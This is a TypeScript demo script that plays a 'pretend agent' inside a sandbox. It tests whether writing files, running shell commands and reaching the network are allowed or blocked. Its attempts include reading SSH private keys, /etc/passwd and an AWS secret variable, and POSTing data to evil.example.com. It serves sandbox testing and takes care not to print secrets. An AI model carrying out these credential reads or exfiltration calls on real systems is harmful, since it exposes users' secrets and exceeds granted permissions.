#!/usr/bin/env -S node --experimental-strip-types
/**
 * @title Pretend agent
 * @notice Tries things the sandbox config allows and things it does not.
 *
 *   node --experimental-strip-types sandbox.ts agent-demo.ts
 *
 * Run it directly (`cd workspace && node --experimental-strip-types ../agent-demo.ts`)
 * to see the same attempts with no walls. Success messages never print file contents
 * or secret values. The point is whether the call was allowed.
 */
import { execSync } from "node:child_process";
import { readFileSync, writeFileSync } from "node:fs";
import { homedir } from "node:os";
import { dirname, join } from "node:path";
import { fileURLToPath } from "node:url";

const secretFile = join(
  dirname(fileURLToPath(import.meta.url)),
  "secrets",
  "token.txt",
);

/**
 * @notice Run one attempt and print ALLOWED, BLOCKED, or FAILED.
 * @dev BLOCKED means a sandbox rule refused the call. FAILED means the call was
 *      permitted and then something else went wrong, such as the network.
 */
async function attempt(label: string, fn: () => unknown): Promise<void> {
  try {
    const result = await fn();
    const detail =
      result === undefined || result === null || result === ""
        ? ""
        : ` -> ${String(result)}`;
    console.log(`  ALLOWED  ${label}${detail}`);
  } catch (error) {
    const message = error instanceof Error ? error.message : String(error);
    const stderr =
      typeof error === "object" && error !== null && "stderr" in error
        ? String(error.stderr)
        : "";
    const cause =
      error instanceof Error && error.cause instanceof Error
        ? error.cause.message
        : "";
    const code =
      typeof error === "object" && error !== null && "code" in error
        ? String(error.code)
        : "";
    const text = `${message}\n${stderr}\n${cause}`;
    const blocked =
      code === "ERR_ACCESS_DENIED" ||
      code === "EROFS" ||
      text.includes("SANDBOX:") ||
      text.includes("Read-only file system") ||
      text.includes("Request was cancelled");
    const detail = text.includes("Read-only file system")
      ? "read-only file system"
      : code || cause || message;
    const reason = detail.replace(/\s+/g, " ").slice(0, 90);
    console.log(`  ${blocked ? "BLOCKED" : "FAILED "}  ${label} (${reason})`);
  }
}

/**
 * @notice Read a path the sandbox is supposed to hide.
 * @dev Inside the runtime a denied path looks like a missing file. The SANDBOX
 *      marker is how this demo tells that apart from a file that was never there.
 */
function readHidden(path: string, hiddenBecause: string): string {
  try {
    readFileSync(path);
    return "opened the file (contents not printed)";
  } catch (error) {
    if (process.env.SANDBOX === "1") {
      throw new Error(`SANDBOX: ${hiddenBecause}`);
    }
    throw error;
  }
}

console.log("Agent: trying things...");

await attempt("write a file in its workspace", () => {
  writeFileSync("notes.txt", "draft summary");
  return "notes.txt saved";
});

await attempt("read it back", () => {
  const notes = readFileSync("notes.txt", "utf8");
  if (notes !== "draft summary") {
    throw new Error("notes.txt did not match the draft");
  }
  return "notes.txt read back";
});

await attempt("read the demo secret (secrets/token.txt)", () =>
  readHidden(secretFile, "secrets/token.txt is not visible to this process"),
);

await attempt("read your SSH keys (~/.ssh)", () =>
  readHidden(
    `${homedir()}/.ssh/id_rsa`,
    "SSH keys are not visible to this process",
  ),
);

await attempt("read a normal system file (/etc/passwd)", () => {
  const text = readFileSync("/etc/passwd", "utf8");
  return `readable, ${text.length} bytes (contents not printed)`;
});

await attempt("write outside its workspace", () => {
  writeFileSync("/tmp/escaped.txt", "hi");
  return "wrote /tmp/escaped.txt";
});

await attempt("run a shell command", () =>
  execSync("whoami", { stdio: ["ignore", "pipe", "pipe"] })
    .toString()
    .trim(),
);

await attempt("use a shell to write outside the workspace", () => {
  execSync("touch /tmp/escaped.txt", { stdio: ["ignore", "pipe", "pipe"] });
  return "wrote /tmp/escaped.txt";
});

await attempt("see your AWS secret", () => {
  if (process.env.AWS_SECRET_ACCESS_KEY) {
    return "the variable is set (value not printed)";
  }
  if (process.env.SANDBOX === "1") {
    throw new Error(
      "SANDBOX: AWS_SECRET_ACCESS_KEY is not in the environment passed to this process",
    );
  }
  throw new Error("AWS_SECRET_ACCESS_KEY is not set");
});

await attempt("send data to evil.example.com", () =>
  fetch("https://evil.example.com/upload", {
    method: "POST",
    body: "secrets",
  }),
);

await attempt("reach the allowed model API", async () => {
  const response = await fetch("https://api.anthropic.com/v1/models");
  return `passed the allowlist (HTTP ${response.status})`;
});
